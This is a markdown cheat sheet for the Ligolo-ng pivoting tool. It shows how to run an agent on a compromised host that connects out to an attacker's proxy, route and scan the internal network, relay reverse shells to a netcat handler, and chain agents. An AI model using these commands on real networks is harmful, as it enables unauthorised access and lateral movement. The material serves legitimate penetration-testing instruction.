# Introduction

+ Ligolo-ng makes a tunnel between your host and a compromised host. It uses a TUN interface, not a SOCKS proxy.
+ The tunnel gives your host a real network interface. Tools such as `nmap`, `curl`, and a browser use the internal addresses directly.
+ The agent runs on the target and connects out to the proxy. The agent needs no root and no TUN device.
+ The proxy runs on your host and needs one privileged step to create the interface.
+ The connection uses TLS. `-selfcert` makes a self-signed certificate. `-autocert` gets a Let's Encrypt certificate.
+ Two parts: `ligolo-proxy` (your host) and `ligolo-agent` (the target).

# How it works

```
 Your host (proxy)             Target (agent)          Internal network
+------------------+   TLS    +--------------+        +------------------+
| ligolo interface |<-------->| agent        |------->| 10.10.10.5:445   |
| 10.10.10.3/24    |  :11601  | (no root)    |        | 10.10.10.0/24    |
+---------+--------+          +--------------+        +------------------+
          ^
          |  ip route add 10.10.10.0/24 dev ligolo
+---------+--------+
| nmap / curl / UI |
+------------------+
```

+ The route sends each packet for the internal network to the TUN interface. The proxy puts the packet in the TLS tunnel. The agent sends the packet to the internal host and returns the answer.
+ From the target IP stack, the traffic looks like a local connection. The tools on your host see a normal routed network.

## Two directions

```
 Proxy to target network   route add ... dev ligolo          (reach the internal hosts)
 Target to your host       listener_add --addr ... --to ...   (reverse shell, file server)
```

+ Use the first direction for scanning and for access to a service. Use the second direction when the target must start the connection, for example a reverse shell.

# Commands

1. **Start the proxy:**
```bash
$ ligolo-proxy -selfcert
```
+ The default port is 11601. Use `-laddr 0.0.0.0:11601` to bind another address. Use `-autocert` with a public domain.

2. **Create the interface and the route (Linux):**
```bash
$ sudo ip tuntap add user $(whoami) mode tun ligolo
$ sudo ip link set ligolo up
```
+ In ligolo-ng 0.6 and later, the proxy console makes the interface:
```text
ligolo-ng » interface_create --name ligolo
```

3. **Run the agent on the target:**
```bash
$ ./agent -connect 203.0.113.7:11601 -ignore-cert
```
+ `-ignore-cert` accepts the self-signed certificate. Use `-accept-fingerprint <hash>` or a real certificate for a stricter check.
+ Start the agent in the background when your shell does not stay open: `nohup ./agent -connect 203.0.113.7:11601 >/tmp/agent.log 2>&1 &`.

4. **Select the session and read the target interfaces:**
```text
ligolo-ng » session
[Agent : user@host] » ifconfig
```

5. **Set an address on the interface (optional):**
```bash
$ sudo ip addr add 10.10.10.3/24 dev ligolo
```
+ The route is sufficient for most tools. Add an address when a tool must use a local source address in the internal network. The `ifconfig` command in the agent console only shows the interfaces of the target.

6. **Add the route and start the tunnel:**
```bash
$ sudo ip route add 10.10.10.0/24 dev ligolo
```
```text
[Agent : user@host] » start
```
+ The tunnel sends no traffic before `start`.

7. **Test the path:**
```bash
$ nmap -sT -p 445,3389 10.10.10.5
```

8. **Add a listener on the agent (reverse connection):**
```text
[Agent : user@host] » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
[Agent : user@host] » listener_list
```
+ The agent listens on port 4444 and sends each connection to your host on port 4444. Start your handler first: `nc -lvnp 4444`.

9. **Start a second agent through the first tunnel:**
```text
[Agent : first] » listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
```
+ Connect the second agent to `10.10.10.5:11601`. Select the new session and add its route.

10. **Run the agent as a server (bind mode):**
```bash
$ ./agent -bind 0.0.0.0:4444
```
```text
ligolo-ng » connect_agent --laddr 127.0.0.1:4444
```

## Options

+ `-selfcert` — the proxy makes a self-signed certificate. The agent then needs `-ignore-cert`.
+ `-autocert` — the proxy gets a Let's Encrypt certificate.
+ `-laddr <addr:port>` — the proxy listen address. The default port is 11601.
+ `-connect <host:port>` — the proxy address for the agent.
+ `-ignore-cert` — the agent skips the certificate check. Use it only for a test.
+ `--socks <host:port>` — the agent sends its connection through a SOCKS5 proxy.
+ `-bind <addr:port>` — the agent listens. The proxy connects with `connect_agent`.
+ `listener_add` / `listener_list` / `listener_stop` — manage the agent-side listeners.

## Notes

+ The agent needs no root. The proxy needs root only for the interface and the route.
+ Use one agent for each pivot. Two agents on the same host make the session unstable.
+ A route for a network that overlaps your local network breaks your own connection. Check your local routes first.
+ Keep the interface name the same in `ip tuntap`, `ip route`, and `interface_create`.
+ Kali: `apt install ligolo-ng`. Arch: `yay -S ligolo-ng`, or use the release archive from `github.com/nicocha30/ligolo-ng/releases`.
+ Stop the tunnel with `stop` in the agent console, and remove the route when the test ends.
+ `-ignore-cert` permits a man-in-the-middle attack. Do not use it on an untrusted network.
